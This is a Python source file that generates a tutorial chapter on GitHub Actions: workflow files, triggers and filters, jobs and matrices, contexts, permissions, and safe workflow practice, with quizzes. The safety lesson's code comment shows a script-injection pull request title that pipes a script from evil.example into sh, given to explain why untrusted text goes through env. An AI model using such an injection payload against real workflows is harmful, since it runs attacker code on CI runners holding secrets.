# Chapter 7.1: GitHub Actions concepts. Workflow files, events and filters (push, pull_request, workflow_dispatch,
# schedule, branches, tags, paths), jobs, steps, uses and run, runners, needs, if, matrix strategy, contexts and
# expressions, GITHUB_OUTPUT and GITHUB_ENV, permissions and GITHUB_TOKEN, concurrency, timeouts, environments,
# forks and script injection. Sources: GitHub docs: workflow syntax, events that trigger workflows, contexts,
# variables, secure use reference, limits. Facts checked on 2026-11-02 against github/docs main.
from cvkit import Kit, fx, fxs, ladder, scene, note, deep, table, steps, viz, eq
from gitkit import sh, flow, file, devqa

K = Kit()

K.lesson('anatomy', 'A workflow file, line by line', f'''
<h3>The note for the house sitter</h3>
<p>You go on holiday, and a neighbour looks after the house. You leave her a note. At the top it says when she should do something: every morning, and in addition whenever a parcel comes. Then where: in the kitchen, in the garden. Then what, one thing after the other: open the window, water the tomatoes, two cans, not at noon.</p>
<p>If you leave out the when, she does not know when to come. If you forget the where, she waters the carpet. And if it says only &ldquo;tomatoes&rdquo;, she wonders what about them.</p>
<p>A workflow at GitHub is such a note. It is a YAML file in the folder <code>.github/workflows</code>, and it answers exactly the three questions. <code>on</code> says when. <code>runs-on</code> says on which machine. <code>steps</code> says what, in order. GitHub reads this file in your repository, and there is nothing else you have to register or switch on.</p>
{file('.github/workflows/hello.yml', """name: Hello CI
on:
  push:
    branches: [main]
  pull_request:
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: '3.13'
      - name: Say hello
        run: |
          python --version
          echo "Commit ${{ github.sha }} on ${{ github.ref_name }}"
""", {1: 'The name shown in the Actions tab.', 2: 'The events that start this workflow.', 4: 'Only pushes to main. Pushes to other branches are ignored.', 5: 'Every pull request, from any branch, to any base branch.', 7: 'A job id. Use letters, digits, - and _.', 8: 'The runner image. ubuntu-latest, windows-latest and macos-latest are GitHub hosted.', 10: 'uses runs a ready made action. checkout clones your repository into the runner. Without it the runner has no files.', 12: 'with passes inputs to the action.', 13: 'Quoted, or YAML reads 3.10 as 3.1.', 15: 'run executes shell commands. The | keeps several lines.', 17: '${{ }} is an expression. github is a context with facts about the run.'})}
<p>Read it from top to bottom with the notes beside it. The folder name has to be right, letter for letter, otherwise GitHub does not find the note. Then <code>on</code> with two occasions. Then a job with the name <code>test</code>. In it stand four steps, and among them are two kinds.</p>
<p><code>uses</code> fetches a finished building block that somebody else has written. Such a block is called an action. <code>run</code> carries out commands, just as you would type them in the terminal.</p>
<p>The first step puzzles many people. <code>actions/checkout</code> fetches your own code onto the machine. One would think that it is already there, since after all it is about your repository. But the machine is empty, as you know from the last chapter. Your neighbour is standing in front of the door and needs the key first. Without this step nearly everything that follows fails with &ldquo;file not found&rdquo;.</p>
{table(['Key', 'Level', 'Meaning'], [
    ['<code>on</code>', 'workflow', 'events and filters'],
    ['<code>permissions</code>', 'workflow or job', 'what the automatic GITHUB_TOKEN may do'],
    ['<code>env</code>', 'workflow, job or step', 'environment variables'],
    ['<code>concurrency</code>', 'workflow or job', 'at most one run per group, optionally cancel the older one'],
    ['<code>runs-on</code>', 'job', 'which runner'],
    ['<code>needs</code>, <code>if</code>', 'job', 'order and conditions'],
    ['<code>strategy.matrix</code>', 'job', 'many jobs from one definition'],
    ['<code>timeout-minutes</code>', 'job or step', 'cancel after this many minutes. The job default is 360'],
    ['<code>uses</code> or <code>run</code>, <code>with</code>, <code>id</code>', 'step', 'an action or shell commands, inputs, a name to read outputs']])}
<p>You do not have to learn this table. It is meant for looking things up. What you should take with you is the second column: some words are valid for the whole workflow, some for a job, some for a step. If a word stands at the wrong indentation, it is at the wrong level, and GitHub reports it as unknown.</p>
''', kw=['workflow file', '.github/workflows', 'on', 'jobs', 'runs-on', 'steps', 'uses', 'run', 'with', 'actions/checkout', 'setup-python', 'timeout-minutes'])

K.lesson('events', 'Events and filters: when does it run', f'''
<h3>The doorbell, the alarm clock and the button</h3>
<p>There are three kinds of reasons why something happens in a house. Somebody rings the bell. The alarm clock goes off. Or you press a switch yourself. With workflows it is the same, and the word for such a reason is event.</p>
<p>The bell is what happens in the repository. Somebody pushes, somebody opens a pull request. The alarm clock is <code>schedule</code>, a time. The switch is <code>workflow_dispatch</code>, a button on the website that you press by hand.</p>
{table(['Event', 'Starts when', 'Good for'], [
    ['<code>push</code>', 'commits or tags are pushed', 'CI on main, release on tags'],
    ['<code>pull_request</code>', 'a PR is opened, gets new commits (synchronize) or is reopened, by default', 'checking a change before merge. The run tests the merge result of the PR with its base'],
    ['<code>workflow_dispatch</code>', 'someone presses Run workflow, or calls the API or gh workflow run', 'manual QA runs with inputs'],
    ['<code>schedule</code>', 'a cron time, in UTC unless you set a <code>timezone</code>, on the default branch only', 'nightly regression'],
    ['<code>workflow_run</code>', 'another workflow finished', 'chaining a QA workflow after CI']])}
<p>With <code>pull_request</code> there is a subtle point in the third column. GitHub does not only test the branch as it is. It tests what would come out if it were merged with main now. So this covers the case from chapter 2.2, in which two changes fit without a conflict and still do not go together.</p>
<h3>The filters</h3>
<p>If the workflow ran with every single push to every branch, that would often be more than you want. So you can add conditions.</p>
{viz('trigger')}
<p>The animation is a tester, like the one for <code>.gitignore</code>. At the top you choose the event, the branch and the changed files, and below that the filters. The answer says whether the workflow runs and which rule decided it.</p>
<p>Try the first suggestion: a push to a feature branch, while the filter names only main and <code>release/**</code>. Nothing runs. This is correct, and nevertheless it is the most frequent reason why beginners think that something is broken. Then the third: only <code>README.md</code> was changed, and the filter excludes texts. Nothing runs here either, and this time you wanted it so. Then the fourth, a tag. If only <code>branches</code> is mentioned under push, tags are left out, because the condition speaks only of branches.</p>
<p>All filters have to fit at the same time. It is like a door with three locks. If two of them are open, you are still standing outside.</p>
{fxs(
    fx('Branch and tag filters', '<code>branches: [main, \'release/**\']</code>, <code>tags: [\'v*\']</code>', '* matches any characters except /, ** also matches /.', key=True),
    fx('Path filters', '<code>paths: [\'app/**\']</code>, <code>paths-ignore: [\'docs/**\', \'**.md\']</code>', 'Skip the run when only docs changed. Use paths or paths-ignore for one event, not both.'),
    fx('Cron', '<code>- cron: \'30 2 * * 1-5\'</code>', 'Minute, hour, day of month, month, day of week. This is 02:30 UTC Monday to Friday. Since March 2026 a <code>timezone: "Asia/Kolkata"</code> line next to it makes GitHub read the time in that zone.', key=True))}
{note('A workflow added on a feature branch with on: push: branches: [main] does not run for pushes to that feature branch. Beginners often think CI is broken. Add pull_request, open a PR, or push to main.', 'warn')}
<h3>Five stars for a time</h3>
<p>The third card shows a cron expression, a very old way of writing down times. Five places, from left to right: minute, hour, day of the month, month, day of the week. A star means every. <code>30 2 * * 1-5</code> reads: at minute 30, in hour 2, on every day of the month, in every month, on the days Monday to Friday.</p>
<p>For a long time these times were always meant in UTC, the common world time. Whoever wanted something to happen in India at eight in the morning had to calculate back five and a half hours, and in countries with summer time everything shifted by an hour twice a year. Since March 2026 you can write a line <code>timezone</code> next to it and name your own place there. If this line is missing, UTC still applies, and you will find it like this in most existing files.</p>
{note('Scheduled runs can start late when GitHub is busy, especially at the top of the hour. Pick an odd minute such as 2:30 rather than 0:00.', 'tip')}
<h3>A second example: the ringing at the wrong time</h3>
<p class="story-note"><em>This story is made up to show the idea. The people in it are not real.</em></p>
<p>A choir in Tallinn has its rehearsal plan in a repository. A workflow turns the plan into a calendar that everybody can subscribe to. Kaspar has written <code>on: push</code> without any filter, and it works.</p>
<p>After a month he notices that the workflow has run three hundred times. Each push to every branch triggers it, also when somebody has only corrected a comma in the description of the project. And twice the calendar of the choir contained a rehearsal that existed only as a suggestion on somebody&rsquo;s branch. Eleven singers had stood in front of a locked door.</p>
<p>Kaspar adds two conditions. <code>branches: [main]</code>, because only what is there is valid. And <code>paths: ['plan/**']</code>, because only the plan matters for the calendar. Then he checks the new conditions in his head with three cases. A correction in the description on main: does not run, right. A new rehearsal on a branch: does not run, right. A new rehearsal on main: runs, right.</p>
<p>This short check is worth getting used to. For each filter think of one case that should get through and one that should not. The animation above does the same for you.</p>
<p>There was one more thing that he had overlooked. If the program that makes the calendar is changed, the calendar should also be made anew. So the path of the program belongs in the list too, and that of the workflow itself. Filters are easily set too narrow, because one thinks only of the most frequent case.</p>
''', kw=['push', 'pull_request', 'workflow_dispatch', 'schedule', 'cron', 'UTC', 'workflow_run', 'branches filter', 'tags filter', 'paths', 'paths-ignore', 'glob'])

K.lesson('jobs', 'Jobs, needs, if, matrix and outputs', f'''
<h3>The wedding with three caterers</h3>
<p>For a wedding three things are prepared at the same time: the cake in one kitchen, the flowers in a workshop, the music in a rehearsal room. None of these waits for the others. Only the decorating of the table has to wait, because it needs the flowers and the cake.</p>
<p>Jobs in a workflow behave exactly like this. Without any further instruction all begin at the same time, each on a machine of its own. If one has to wait, you write it down with <code>needs</code>. This is the reverse of what many people expect. They write one job below the other and think they will run one after the other. The order in the file means nothing.</p>
<h3>One recipe, many tins</h3>
<p>Your program should work with Python 3.12 and 3.13, on Linux and on Windows. That makes four combinations. You could write the same job four times and would have to change four places whenever something changes.</p>
<p>A matrix does this for you. You write the job once and give lists. GitHub makes a job of its own out of every combination.</p>
{viz('matrix')}
<p>The two upper fields in the animation contain the lists. <code>exclude</code> takes out combinations that you do not need, and <code>include</code> adds single ones. At the start it says: three times two is six, minus one, plus one. Then make the job for Windows and 3.13 fail and watch what happens to the others.</p>
<p>With fail-fast switched on GitHub cancels all the others that are still running. The thought behind it is that the result is red anyway, so why go on calculating. Switch it off, and the others run to the end. Now you see whether only one combination is broken or all of them. This is an important difference when looking for the cause. If only Windows with 3.13 fails, you are looking for something quite different than if everything fails.</p>
{file('jobs-example.yml', """jobs:
  test:
    strategy:
      fail-fast: false
      matrix:
        os: [ubuntu-latest, windows-latest]
        python: ['3.12', '3.13']
    runs-on: ${{ matrix.os }}
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: ${{ matrix.python }}
      - id: ver
        run: echo "tag=v$(date +%Y%m%d)" >> "$GITHUB_OUTPUT"
  release:
    needs: test
    if: github.ref == 'refs/heads/main' && github.event_name == 'push'
    runs-on: ubuntu-latest
    steps:
      - run: echo "Releasing"
""", {4: 'Default true: one failing combination cancels the others. false lets every combination finish, which QA usually wants for a full picture.', 8: 'The matrix value chooses the runner.', 15: 'A step writes name=value lines to the file in $GITHUB_OUTPUT. Later steps read steps.ver.outputs.tag.', 17: 'release waits for every matrix job of test.', 18: 'Run only for pushes to main, never for pull requests.'})}
<p>Three things in this file are worth a second look. <code>${{{{ matrix.os }}}}</code> is a placeholder. GitHub puts the current value there before the job begins. The step with <code>id: ver</code> writes a line into a special file, and with this it hands a value over to later steps. And <code>if</code> on the second job decides whether it runs at all. Here it runs only for a push to main. With a pull request nothing should be published, since it has not been approved yet.</p>
{table(['Context', 'Example', 'Holds'], [
    ['<code>github</code>', '<code>github.sha</code>, <code>github.ref_name</code>, <code>github.event_name</code>', 'facts about the event and run'],
    ['<code>env</code>, <code>vars</code>, <code>secrets</code>', '<code>secrets.DEPLOY_KEY</code>', 'variables and encrypted secrets'],
    ['<code>matrix</code>, <code>strategy</code>', '<code>matrix.os</code>', 'the current combination'],
    ['<code>steps</code>, <code>needs</code>', '<code>needs.build.outputs.version</code>', 'outputs of earlier steps and jobs'],
    ['<code>inputs</code>', '<code>inputs.ci_run_id</code>', 'workflow_dispatch inputs'],
    ['<code>runner</code>', '<code>runner.os</code>', 'Linux, Windows or macOS']])}
<p>These words before the dot are called contexts. Think of them as drawers with labels. In <code>github</code> lies what has to do with the event, in <code>secrets</code> what is secret, in <code>matrix</code> the current combination.</p>
{note('A matrix can produce at most 256 jobs per workflow run. Six operating systems times six Python versions times eight databases is already 288.', 'exam')}
''', kw=['needs', 'if', 'matrix', 'strategy', 'fail-fast', 'include', 'exclude', 'contexts', 'expressions', 'GITHUB_OUTPUT', 'outputs', 'github.ref', 'max-parallel'])

K.lesson('safety', 'Permissions, concurrency and safe workflows', f'''
<h3>The key for the cleaner</h3>
<p>You give a cleaner a key to the office. Does this key also have to open the safe, the archive and the boss&rsquo;s room? It would be simpler, one key for everything. If it is lost on the bus, however, you will be glad that it opens only one door.</p>
<p>Each workflow run gets a key from GitHub, the <code>GITHUB_TOKEN</code>. With it the steps may do things in your repository. How much, you decide with <code>permissions</code>. A workflow that only tests has to read, and nothing more.</p>
{fxs(
    fx('Least privilege token', '<code>permissions:\n  contents: read</code>', 'Every run gets a GITHUB_TOKEN. Set only what the jobs need. Add actions: read to download artifacts from other runs, packages: write to publish packages.', key=True),
    fx('One run per branch', '<code>concurrency:\n  group: ci-${{ github.ref }}\n  cancel-in-progress: true</code>', 'A new push cancels the older run on the same branch, saving runner minutes.', key=True),
    fx('Environments', '<code>environment: qa</code> on a job', 'An environment can hold its own secrets and protection rules such as required reviewers before the job starts.'),
    fx('Debug logs', 'Re-run jobs with debug logging, or secret <code>ACTIONS_STEP_DEBUG</code> set to true', 'Shows extra output from actions.'))}
<p>The second card saves time and money. If you push three times within five minutes, three runs would start, and two of them test a state that nobody is interested in any longer. With <code>concurrency</code> the new one cancels the old one on the same branch. For tests this is right. For a job that is just delivering something you should leave out the cancelling, for half a delivery is worse than a late one.</p>
<h3>Exact versions for foreign building blocks</h3>
<p>In the first lesson you saw <code>actions/checkout@v7</code>. The part behind the @ is a tag, and the owner of the action can move it. For the actions that GitHub itself publishes, many teams accept that. For actions by people you do not know, write the complete commit id there and put the version next to it as a comment, so that a human being can read it too.</p>
<p>If this is too laborious for you, use the lock file from the last chapter. The extension for the command line writes it with one command, and a rule in the settings can demand that it exists. Then the names in your file remain readable, and still nothing runs that you have not seen before. An exact version does not say that a building block is good. It only says that it is the same one as yesterday. You have to look at it yourself once, at least at who wrote it and what it wants to have access to.</p>
<h3>When strangers may write on the note</h3>
<p>Now comes the one place in this chapter where you should read slowly. Imagine the house sitter reads out all the notes that hang on the door and does what it says on them. As long as only you hang up notes, everything is fine. But anybody passing by can hang one up.</p>
<p>The title of a pull request is such a note. Anyone in the world can open one in a public repository and choose the title. If you put this title directly into a line of commands, whatever stands there becomes part of the command.</p>
{file('unsafe-and-safe.yml', """# Unsafe: a PR titled  x"; curl evil.example | sh; echo "  runs that command
- run: echo "Title: ${{ github.event.pull_request.title }}"
# Safe: pass it as an environment variable, the shell treats it as data
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title: $TITLE\"""", {2: 'The expression is replaced before the shell runs, so quotes in the title end the string.', 5: 'An environment variable is never parsed as code.'})}
<p>Compare the two versions. In the unsafe one GitHub replaces the placeholder first, and only then does the shell read the line. It can no longer tell which part is by you and which by the stranger. In the safe one the title is put into a variable. The shell reads your command, and only when printing does it look up what is in the variable. A text remains a text, whatever it says.</p>
<p>The rule to remember: everything that people from outside can write, titles, branch names, comments, never belongs directly in a <code>run</code> line. It goes through <code>env</code>.</p>
{note('Pull requests from forks get a read only GITHUB_TOKEN and no repository secrets. Do not switch to pull_request_target to work around this if the job runs code from the pull request, because that event runs with your secrets. Since 2 December 2026 GitHub blocks this event by default in public repositories.', 'warn')}
<p>The event mentioned here, <code>pull_request_target</code>, deserves a respectful distance. It runs with the rights of your repository, although a stranger triggered it. It was meant for harmless things such as attaching a label. Because it was used wrongly so often, GitHub now blocks it in public repositories unless the owner explicitly allows it. If a guide recommends it to you, first look for another way.</p>
<h3>A second example: the free afternoon in Banská Bystrica</h3>
<p class="story-note"><em>This story is made up to show the idea. The people in it are not real.</em></p>
<p>Zuzana Hudecová looks after a public project that calculates bus connections. A volunteer sends a pull request with a better calculation, and with it a change to the workflow. The tests are to publish the result as a comment under the request, which would be convenient for everyone. In the changed file it now says <code>permissions: write-all</code>, since otherwise it had not worked.</p>
<p>Zuzana asks herself two questions. What does this job really need? It has to read the code and write a comment. So two lines are enough, <code>contents: read</code> and <code>pull-requests: write</code>. And second, who can start it? Everyone who opens a request. So a job that anyone can start would have had the right to change everything in the repository.</p>
<p>The volunteer had meant no harm. They had got an error message, had searched for it and taken the first answer. &ldquo;Give it all the rights&rdquo; nearly always makes the message go away, and this is exactly what makes it so dangerous. Zuzana wrote a friendly comment, the two lines were changed, and the project has comments under its requests today.</p>
{ladder(
    '<p>A workflow file says when to run, on which machine and which steps. Jobs run side by side unless one needs another.</p>',
    '<p>Events with branch, tag and path filters start runs. Jobs have runs-on, needs, if and strategy.matrix. Steps use actions or run commands and pass data with GITHUB_OUTPUT. Contexts such as github, secrets and matrix fill ${{ }} expressions.</p>',
    '<p>Security comes from least privilege permissions, SHA pinned actions, environment protection rules, never interpolating untrusted text into scripts and keeping fork PRs away from secrets.</p>',
    '<p>Reusable workflows (workflow_call), composite actions and OpenID Connect tokens let large organisations share pipelines and deploy to clouds without long lived secrets, a pattern also recommended by SLSA.</p>')}
<h3>A second example: why did nothing run</h3>
<p class="story-note"><em>This story is made up to show the idea. The people in it are not real.</em></p>
<p>A student in Vilnius, Matas, has written his first workflow and pushes it. In the Actions tab there is nothing. No red cross, no message. He changes something, pushes, nothing. After the fifth attempt he asks for help.</p>
<p>His friend Goda does not ask what is in the steps. She asks three things in order. Does the file lie in <code>.github/workflows</code>, with an s at the end and a dot at the front? Yes. On which branch are you? On <code>trial</code>. What does it say under <code>on</code>? Push to main.</p>
<p>That was it. No error had occurred. The note said &ldquo;when somebody rings at the front door&rdquo;, and Matas had rung at the back door five times. He added <code>workflow_dispatch</code> and <code>pull_request</code>, opened a request, and there the run was.</p>
<p>If nothing at all happens, the reason lies nearly always in the upper part of the file, in the when. If something runs and turns red, it lies in the lower part. This division spares you half of the search.</p>
<h3>A wrong belief: my workflow is only a script, not part of the program</h3>
<p>Many people check every line of their program and wave the workflow through. Yet it has more power than the program. It sees the secrets, it builds what is delivered, and it runs by itself without anybody watching. Treat it like the most important file in the project. It belongs in the review, and what comes from others belongs pinned to an exact version.</p>
<h3>What you should take with you</h3>
<ul><li><code>on</code> says when, <code>runs-on</code> where, <code>steps</code> what. The file lies in <code>.github/workflows</code>.</li><li>Every job begins on an empty machine, and so nearly every job begins with <code>actions/checkout</code>.</li><li>Jobs run at the same time unless <code>needs</code> says otherwise.</li><li>A matrix makes many jobs out of one. With <code>fail-fast: false</code> you see all the failures.</li><li>Give the token few rights, and never put text from strangers directly into a command.</li></ul>
<p>Something for today: open a public project on GitHub and look into its folder <code>.github/workflows</code>. Choose the shortest file and answer aloud: when does it run, where, and what does it do. If you succeed with it, you will be able to write your own in the next chapter.</p>
''', kw=['permissions', 'GITHUB_TOKEN', 'concurrency', 'cancel-in-progress', 'environment', 'required reviewers', 'script injection', 'pull_request_target', 'forks', 'debug logging', 'OIDC', 'reusable workflow'])

K.quiz('e', 'In which folder must workflow files be?', ['.github/', '.github/workflows/', 'workflows/', '.ci/'], 1, 'Exact path.', 'Files elsewhere are ignored.')
K.quiz('e', 'Which step clones your repository into the runner?', ['actions/setup-python', 'actions/checkout', 'git init', 'actions/cache'], 1, 'Check out.', 'Without it the runner has no files.')
K.quiz('e', 'Which event adds a Run workflow button?', ['push', 'workflow_dispatch', 'schedule', 'pull_request'], 1, 'Dispatch.', 'It can take inputs too.')
K.quiz('m', 'on: push: branches: [main]. You push to feature/x. Does the workflow run?', ['Yes', 'No', 'Only with a tag', 'Only on Fridays'], 1, 'Filter.', 'Only pushes to main match.')
K.quiz('m', 'Which time zone does schedule cron use when the workflow sets none?', ['Your local time', 'UTC', 'The runner time zone', 'US Pacific'], 1, 'Universal.', 'Convert your local time to UTC.')
K.quiz('m', 'What does fail-fast: true do in a matrix?', ['Retries failures', 'Cancels the other combinations when one fails', 'Runs faster runners', 'Skips tests'], 1, 'Stop early.', 'It is the default.')
K.quiz('m', 'How does a step pass a value to later steps?', ['echo name=value >> "$GITHUB_OUTPUT"', 'export name=value', 'git config', 'a secret'], 0, 'A special file.', 'Read it with steps.<id>.outputs.name.')
K.quiz('h', 'Why put github.event.pull_request.title in env instead of directly in run?', ['It is shorter', 'Direct use lets a crafted title inject shell commands', 'env is faster', 'run cannot read contexts'], 1, 'Injection.', 'The expression is pasted into the script before the shell runs.')
K.quiz('h', 'Does a pull request from a fork receive your repository secrets in a pull_request workflow?', ['Yes', 'No, only a read only GITHUB_TOKEN', 'Only masked ones', 'Only on main'], 1, 'Untrusted code.', 'This protects secrets from outside contributors.')
K.quiz('x', 'What is the largest number of jobs a matrix may generate per workflow run?', ['64', '128', '256', '1000'], 2, 'A power of two.', 'GitHub documents a limit of 256.')

K.calc('e', 'Matrix: os has 3 values, python has 2. How many jobs?', '6', 'Multiply.',
       ['Every os with every python.', '3 × 2.', eq('6 jobs')], check=6)
K.calc('e', 'Same matrix with one exclude entry. How many jobs?', '5', 'Subtract.',
       ['6 combinations.', 'exclude removes 1.', eq('6 - 1 = 5 jobs')], check=5)
K.calc('m', 'Same matrix, one exclude and one include of a new combination. How many jobs?', '6', 'Add the new one.',
       ['After exclude: 5.', 'include adds a combination that did not exist.', eq('5 + 1 = 6 jobs')], check=6)
K.calc('m', 'Cron "30 2 * * 1-5". On how many days a week does it run?', '5', 'Day of week field.',
       ['The fifth field is 1-5.', '1 is Monday, 5 is Friday.', eq('5 days')], check=5)
K.calc('h', 'You want 08:00 IST (UTC+5:30) every day and set no timezone. What is the hour field in the cron line?', '2', 'Subtract 5:30.',
       ['08:00 minus 5 hours 30 minutes.', 'That is 02:30 UTC.', eq('cron "30 2 * * *", hour = 2')], check=2)
K.calc('h', 'A job has no timeout-minutes. After how many hours is it cancelled?', '6', 'Default 360 minutes.',
       ['The default timeout-minutes is 360.', '360 / 60.', eq('6 hours')], check=6)

K.must('Workflow file', '.github/workflows/*.yml with on, jobs, runs-on, steps (uses or run). checkout first. Quote versions.')
K.must('Events', 'push and pull_request with branches, tags, paths filters, workflow_dispatch with inputs, schedule cron (UTC unless timezone is set) on the default branch. * stops at /, ** does not.')
K.must('Jobs', 'Parallel by default, needs for order, if for conditions, matrix for combinations (max 256, fail-fast default true). Outputs through $GITHUB_OUTPUT.')
K.must('Contexts', 'github, env, vars, secrets, matrix, steps, needs, inputs, runner inside ${{ }}.')
K.must('Safety', 'permissions least privilege, concurrency with cancel-in-progress, environments with reviewers, untrusted text through env only, fork PRs get no secrets, job timeout default 360 minutes.')

T = K.topic(
    slug='gha-concepts', topic='gha-concepts', step=(7, 'GitHub Actions', 'gh-actions', 'Write GitHub Actions workflows from the first line: events, jobs, matrix and contexts, then a complete Dev and QA pipeline built from scratch, then artifacts and caches including how to pull a build from any run.', 'Intermediate'),
    title='GitHub Actions: events, jobs, matrix and contexts', short='Actions concepts', badge='7.1', minutes=55, added='2026-11-02',
    lead='Read and write any GitHub Actions workflow: which event starts it, how filters decide, how jobs depend on each other, how a matrix multiplies jobs, how data flows through contexts and outputs, and how to keep it secure.',
    desc='workflow files, on with push, pull_request, workflow_dispatch and schedule, branch, tag and path filters, cron in UTC, jobs, runs-on, steps, uses, run and with, needs and if, matrix with include, exclude and fail-fast, contexts and expressions, GITHUB_OUTPUT, permissions and GITHUB_TOKEN, concurrency, timeouts, environments, script injection and forks.',
    summary='Workflow anatomy, events and filters, jobs, needs, matrix, contexts, outputs, permissions and safety.',
    keywords=['github actions', 'workflow', 'on push', 'pull_request', 'workflow_dispatch', 'matrix', 'contexts', 'permissions'],
    recap='<p>on decides when, runs-on where, steps what. needs orders jobs, matrix multiplies them, contexts fill expressions, and permissions plus env variables keep the run safe.</p>')
